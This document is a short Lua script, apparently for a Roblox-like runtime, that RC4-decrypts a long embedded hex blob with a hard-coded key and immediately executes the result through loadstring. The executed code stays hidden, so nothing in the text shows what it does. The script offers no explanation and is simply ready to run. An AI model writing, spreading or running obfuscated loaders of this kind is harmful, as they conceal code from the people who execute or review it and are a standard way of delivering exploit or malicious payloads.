--[[ ⚓ El Capitan on top ]]
local k="6b64e86f70f783d0254c49de1e20f704eb888c2c195f0a9186044ffa0441d570"
local d="0fe0880b4ee82664538d8295a7a64cd014599dcd376864fd40bf703f8e5ae5562e41f22ba15d0f54c859886b2f0b942d3181e0f1c8094b0436dd0680279db96af36556ecca2f2c042b6e25c2760623079042f1daa36e34577e00d6cad5456bdc5626642ca492a571ea892b6c0fa6537f760ab58fea7bd10952ccc12918c4f98fda2d2d87124d721744612bc6dba12bee9e1375dbb93c1462c97f6ec00bcfd369280f82e42f614ff208d86a355e0b23c7a008fd4f4bd68c5ad06d0b061ffc4cdf833f8470f5fdbd062720f8ceb7a96d1cbadd156733d6dc69de807bb9a4f5fcedd4001d23a75630078a319af8d86c203ce6587759047888cfa0d18f0a7c77345834af3f458bc06d0365d3a746d89e72f46f0797c492302a2237b22cc2f31553d9b2a2f16aacbb651464896624be16f05e7a37306d05eb20e7bee428e84867a7d58a51c3302be758cd31b6a05006ef0193c7fd763c02cb6e4011bc55c52bc0b8f2f9408e3e9cff89cfa7d3edba831efd753aaa53d7f4dac9e70ea2601aa2838389fe62550642eb5e60e4b7a87168fc08d2fa59a7b8a2af3effa5803ed28a5e86c80bd93e2fdb0c88cac74a1a7470e5283a57d0e4915ff584f527da17a16ca9e01d7c24be8e5a81dc9f7b508a9077f2dee89db857a694b973776b30137cf3f4c311ee2c2a2d201de02f0f26225f96e2ab23e6226ccbea21087239fc0ed74e728260055dce257b3669c3517d07ad56768b780197f935975ce06285d39960167ecc5570b2bbda6ab491d05eec9dbcc787dcc281b657eb9d59183b55c8c761ac90809c559e9619f8b0c170a901aafc4fa0d706062e66b3671f3adfd5"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
